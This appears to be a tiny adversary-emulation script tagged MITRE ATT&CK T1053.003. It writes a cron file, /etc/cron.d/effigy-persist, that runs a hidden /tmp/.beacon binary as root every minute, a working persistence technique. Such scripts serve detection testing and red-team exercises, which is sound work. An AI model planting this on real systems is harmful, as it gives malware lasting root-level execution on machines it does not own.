#!/usr/bin/env bash
# T1053.003 - Scheduled Task/Job: Cron
set -e
echo '* * * * * root /tmp/.beacon' > /etc/cron.d/effigy-persist
